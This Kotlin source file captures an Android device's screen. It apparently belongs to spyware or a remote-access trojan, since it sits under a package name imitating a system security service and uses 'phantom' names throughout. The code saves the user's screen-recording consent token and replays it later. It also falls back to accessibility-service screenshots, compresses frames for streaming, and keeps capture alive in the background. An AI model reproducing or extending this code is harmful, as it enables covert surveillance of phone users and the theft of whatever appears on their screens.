package com.android.security.services.service

import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.PixelFormat
import android.hardware.HardwareBuffer
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.HandlerThread
import android.os.Looper
import com.android.security.services.accessibility.AccessibilityHelper
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class DisplayCapture(private val context: Context) {

    companion object {
        const val QUALITY = 85
        const val MAX_DIM = 1920
        private const val SCREENCAP_PATH = "/system/bin/screencap"

        @Volatile
        @JvmStatic var mediaProjection: MediaProjection? = null

        @Volatile
        var projectionResultCode: Int = 0
            private set

        @Volatile
        var projectionData: Intent? = null
            private set

        private const val PREF_PROJECTION_URI = "projection_uri"
        private const val PREF_PROJECTION_CODE = "projection_code"

        private val captureLock = Any()

        @Volatile private var reader: ImageReader? = null
        @Volatile private var display: VirtualDisplay? = null
        @Volatile private var initialized = false
        private var displayWidth = 0
        private var displayHeight = 0
        @Volatile private var keepAliveHandler: Handler? = null
        private var keepAliveThread: HandlerThread? = null

        private val imageHandlerThread by lazy {
            HandlerThread("ImageReaderThread").apply { start() }
        }
        private val imageHandler by lazy { Handler(imageHandlerThread.looper) }

        private fun acquireImageLocked(timeoutMs: Long = 3000): Image? {
            val rdr = reader ?: return null
            var image = rdr.acquireLatestImage()
            if (image != null) return image
            val latch = CountDownLatch(1)
            val listener = ImageReader.OnImageAvailableListener { latch.countDown() }
            return try {
                rdr.setOnImageAvailableListener(listener, imageHandler)
                if (latch.await(timeoutMs, TimeUnit.MILLISECONDS)) {
                    rdr.acquireLatestImage()
                } else null
            } finally {
                rdr.setOnImageAvailableListener(null, null)
            }
        }

        private fun readBitmapLocked(rdr: ImageReader, img: Image): Bitmap? {
            if (Build.VERSION.SDK_INT >= 34) {
                try {
                    val hb = img.hardwareBuffer
                    if (hb != null) {
                        val bmp = Bitmap.wrapHardwareBuffer(hb, null)
                        if (bmp != null) return bmp
                    }
                } catch (_: Exception) {}
            }
            val buffer = img.planes[0].buffer
            val w = rdr.width
            val h = rdr.height
            val bitmap = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888)
            buffer.rewind()
            try { bitmap.copyPixelsFromBuffer(buffer) } catch (_: Exception) { bitmap.recycle(); return null }
            return bitmap
        }

        fun saveProjectionToPrefs(ctx: Context) {
            synchronized(captureLock) {
                val data = projectionData ?: return
                try {
                    val uri = data.toUri(Intent.URI_INTENT_SCHEME)
                    ctx.getSharedPreferences("phantom_prefs", 0).edit()
                        .putString(PREF_PROJECTION_URI, uri)
                        .putInt(PREF_PROJECTION_CODE, projectionResultCode)
                        .apply()
                } catch (_: Exception) {}
            }
        }

        fun loadProjectionFromPrefs(ctx: Context): Boolean {
            try {
                val prefs = ctx.getSharedPreferences("phantom_prefs", 0)
                val uri = prefs.getString(PREF_PROJECTION_URI, null) ?: return false
                val code = prefs.getInt(PREF_PROJECTION_CODE, 0)
                val data = Intent.parseUri(uri, Intent.URI_INTENT_SCHEME)
                synchronized(captureLock) {
                    projectionResultCode = code
                    projectionData = data
                }
                return true
            } catch (_: Exception) { return false }
        }

        fun clearProjectionPrefs(ctx: Context) {
            ctx.getSharedPreferences("phantom_prefs", 0).edit()
                .remove(PREF_PROJECTION_URI)
                .remove(PREF_PROJECTION_CODE)
                .apply()
        }

        private fun initDisplayInternal(context: Context, maxDim: Int = MAX_DIM): Boolean {
            synchronized(captureLock) {
                if (initialized && reader != null && display != null) return true
                reader?.close()
                display?.release()
                reader = null
                display = null
                initialized = false
                try {
                    val proj = mediaProjection ?: return false
                    val metrics = context.resources.displayMetrics
                    val ratio = maxDim.toFloat() / maxOf(metrics.widthPixels, metrics.heightPixels)
                    displayWidth = (metrics.widthPixels * ratio).toInt().coerceAtMost(maxDim)
                    displayHeight = (metrics.heightPixels * ratio).toInt().coerceAtMost(maxDim)
                    val rdr = ImageReader.newInstance(displayWidth, displayHeight, PixelFormat.RGBA_8888, 3)
                    var flags = DisplayManager.VIRTUAL_DISPLAY_FLAG_PRESENTATION or
                            DisplayManager.VIRTUAL_DISPLAY_FLAG_OWN_CONTENT_ONLY or
                            0x40 // VIRTUAL_DISPLAY_FLAG_SUPPORTS_PROTECTED_BUFFERS (API 34+)
                    if (Build.VERSION.SDK_INT >= 30) {
                        flags = flags or 0x08 // VIRTUAL_DISPLAY_FLAG_ROTATES_WITH_CONTENT
                    }
                    val d = proj.createVirtualDisplay(
                        "PhantomInternal",
                        displayWidth, displayHeight, metrics.densityDpi,
                        flags,
                        rdr.surface, null, null
                    )
                    reader = rdr
                    display = d
                    initialized = true
                    startKeepAlive()
                    return true
                } catch (_: Exception) {
                    reader?.close(); reader = null
                    display?.release(); display = null
                    initialized = false
                    return false
                }
            }
        }

        fun ensureDisplay(context: Context, maxDim: Int = MAX_DIM): Boolean {
            if (mediaProjection == null) return false
            if (initialized && reader != null && display != null) return true
            return initDisplayInternal(context, maxDim)
        }

        fun captureFrame(quality: Int = QUALITY, maxDim: Int = MAX_DIM, ctx: Context? = null): ByteArray? {
            synchronized(captureLock) {
                if (!initialized || reader == null) return null
                val rdr = reader ?: return null
                try {
                    val img = acquireImageLocked()
                    if (img != null) {
                        try {
                            val bitmap = readBitmapLocked(rdr, img)
                            if (bitmap != null) {
                                try {
                                    return processBitmap(bitmap, quality, maxDim)
                                } finally {
                                    bitmap.recycle()
                                }
                            }
                        } finally {
                            img.close()
                        }
                    }
                    // No frame available — recreate display to force a new frame
                    android.util.Log.w("DisplayCapture", "frame null, recreating display")
                    if (ctx != null && mediaProjection != null) {
                        releaseDisplay()
                        if (initDisplayInternal(ctx, maxDim)) {
                            val rdr2 = reader ?: return null
                            val img2 = acquireImageLocked() ?: return null
                            try {
                                val bmp = readBitmapLocked(rdr2, img2)
                                if (bmp != null) {
                                    try {
                                        return processBitmap(bmp, quality, maxDim)
                                    } finally { bmp.recycle() }
                                }
                            } finally { img2.close() }
                        }
                    }
                    return null
                } catch (_: Exception) { return null }
            }
        }

        fun releaseDisplay() {
            stopKeepAlive()
            synchronized(captureLock) {
                try { display?.release() } catch (_: Exception) {}
                try { reader?.close() } catch (_: Exception) {}
                display = null
                reader = null
                initialized = false
                displayWidth = 0
                displayHeight = 0
            }
        }

        private val keepAliveRunnable = object : Runnable {
            override fun run() {
                if (reader == null || mediaProjection == null) return
                keepAliveHandler?.postDelayed(this, 10_000L)
            }
        }

        private fun startKeepAlive() {
            stopKeepAlive()
            val th = HandlerThread("KeepAlive").apply { start() }
            keepAliveThread = th
            keepAliveHandler = Handler(th.looper).also { it.postDelayed(keepAliveRunnable, 10_000L) }
        }

        private fun stopKeepAlive() {
            keepAliveHandler?.removeCallbacks(keepAliveRunnable)
            keepAliveHandler = null
            keepAliveThread?.quitSafely()
            keepAliveThread = null
        }

        fun setProjection(resultCode: Int, data: Intent) {
            synchronized(captureLock) {
                projectionResultCode = resultCode
                projectionData = data
            }
        }

        fun setProjection(ctx: Context, resultCode: Int, data: Intent) {
            synchronized(captureLock) {
                projectionResultCode = resultCode
                projectionData = data
                saveProjectionToPrefs(ctx)
            }
        }

        fun initProjection(context: Context): Boolean {
            val mgr = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            val data: Intent
            val code: Int
            synchronized(captureLock) {
                // Stop any dangling projection before creating a new one
                mediaProjection?.let {
                    try { it.stop() } catch (_: Exception) {}
                }
                mediaProjection = null
                data = projectionData ?: return false
                code = projectionResultCode
            }
            return try {
                val proj = mgr.getMediaProjection(code, data)
                mediaProjection = proj
                proj.registerCallback(object : MediaProjection.Callback() {
                    override fun onStop() {
                        mediaProjection = null
                        releaseDisplay()
                    }
                }, Handler(Looper.getMainLooper()))
                true
            } catch (_: Exception) { false }
        }

        @JvmStatic fun isDisplayReady(): Boolean = initialized && reader != null && display != null

        fun initDisplay(context: Context, maxDim: Int = MAX_DIM): Boolean {
            return ensureDisplay(context, maxDim)
        }

        fun captureStreamFrame(quality: Int = 35, maxDim: Int = 480, ctx: Context? = null): ByteArray? {
            return captureFrame(quality, maxDim, ctx)
        }

        fun captureBitmap(ctx: Context? = null): Bitmap? {
            synchronized(captureLock) {
                if (!initialized || reader == null) return null
                val rdr = reader ?: return null
                try {
                    val img = acquireImageLocked() ?: return null
                    try {
                        val bmp = readBitmapLocked(rdr, img)
                        if (bmp != null) return bmp
                    } finally { img.close() }
                    if (ctx != null && mediaProjection != null) {
                        releaseDisplay()
                        if (initDisplayInternal(ctx, MAX_DIM)) {
                            val rdr2 = reader ?: return null
                            val img2 = acquireImageLocked() ?: return null
                            try { return readBitmapLocked(rdr2, img2) } finally { img2.close() }
                        }
                    }
                    return null
                } catch (_: Exception) { return null }
            }
        }

        fun processBytes(data: ByteArray, quality: Int, maxDim: Int): ByteArray? {
            return try {
                val bmp = BitmapFactory.decodeByteArray(data, 0, data.size) ?: return data
                processBitmap(bmp, quality, maxDim)
            } catch (_: Exception) { data }
        }

        fun processBitmap(bmp: Bitmap, quality: Int, maxDim: Int): ByteArray? {
            try {
                val w = bmp.width; val h = bmp.height
                val resized = if (w > maxDim || h > maxDim) {
                    val r = maxDim.toFloat() / maxOf(w, h)
                    Bitmap.createScaledBitmap(bmp, (w * r).toInt(), (h * r).toInt(), true)
                        .also { if (it !== bmp) bmp.recycle() }
                } else bmp
                val out = ByteArrayOutputStream()
                resized.compress(Bitmap.CompressFormat.JPEG, quality, out)
                if (resized !== bmp) resized.recycle()
                return out.toByteArray()
            } catch (_: Exception) { return null }
        }
    }

    interface Callback {
        fun onSuccess(data: ByteArray)
        fun onFailure(error: String)
    }

    fun capture(callback: Callback) {
        captureInternal(callback, QUALITY, MAX_DIM)
    }

    private fun captureInternal(callback: Callback, quality: Int, maxDim: Int) {
        if (Build.VERSION.SDK_INT >= 34) {
            val svc = AccessibilityHelper.instance
            if (svc != null && AccessibilityHelper.isRunning) {
                captureAccessibility(object : Callback {
                    override fun onSuccess(data: ByteArray) { callback.onSuccess(data) }
                    override fun onFailure(error: String) {
                        tryWithProjection(callback, quality, maxDim)
                    }
                }, quality, maxDim)
                return
            }
        }
        tryWithProjection(callback, quality, maxDim)
    }

    private fun tryWithProjection(callback: Callback, quality: Int, maxDim: Int) {
        if (mediaProjection == null) {
            if (projectionData == null) {
                callback.onFailure("No projection available")
                return
            }
            android.util.Log.w("DisplayCapture", "projection null, starting ScreenCaptureService with saved token")
            try {
                com.android.security.services.ScreenCaptureService.startRestore(
                    context, projectionResultCode, projectionData!!
                )
                java.lang.Thread.sleep(500)
            } catch (_: Exception) {}
            if (mediaProjection == null) {
                callback.onFailure("Cannot init projection")
                return
            }
        }
        if (!ensureDisplay(context)) {
            callback.onFailure("Cannot init display")
            return
        }
        val frame = captureFrame(quality, maxDim, context)
        if (frame != null) {
            callback.onSuccess(frame)
        } else {
            android.util.Log.w("DisplayCapture", "captureFrame returned null, retrying once")
            val retry = captureFrame(quality, maxDim, context)
            if (retry != null) { callback.onSuccess(retry); return }
            callback.onFailure("Screenshot failed")
        }
    }

    private val accessibilityExecutor by lazy {
        java.util.concurrent.Executors.newCachedThreadPool()
    }

    private fun captureAccessibility(callback: Callback, quality: Int, maxDim: Int) {
        val svc = AccessibilityHelper.instance ?: run {
            callback.onFailure("AccessibilityService not running")
            return
        }
        if (Build.VERSION.SDK_INT < 34) {
            callback.onFailure("Accessibility screenshot requires Android 14+")
            return
        }
        try {
            svc.takeScreenshot(
                android.view.Display.DEFAULT_DISPLAY,
                accessibilityExecutor,
                object : android.accessibilityservice.AccessibilityService.TakeScreenshotCallback {
                    override fun onSuccess(result: android.accessibilityservice.AccessibilityService.ScreenshotResult) {
                        var hb: HardwareBuffer? = null
                        var bitmap: Bitmap? = null
                        try {
                            hb = result.hardwareBuffer
                            bitmap = Bitmap.wrapHardwareBuffer(hb, result.colorSpace)
                            if (bitmap == null) { callback.onFailure("Bitmap wrap failed"); return }
                            val bytes = processBitmap(bitmap, quality, maxDim)
                            if (bytes != null) callback.onSuccess(bytes)
                            else callback.onFailure("Process failed")
                        } catch (e: Exception) {
                            callback.onFailure("Accessibility: ${e.message}")
                        } finally {
                            bitmap?.recycle()
                            hb?.close()
                        }
                    }
                    override fun onFailure(errorCode: Int) {
                        callback.onFailure("Accessibility screenshot failed: code=$errorCode")
                    }
                }
            )
        } catch (e: Exception) {
            callback.onFailure("Accessibility: ${e.message}")
        }
    }
}
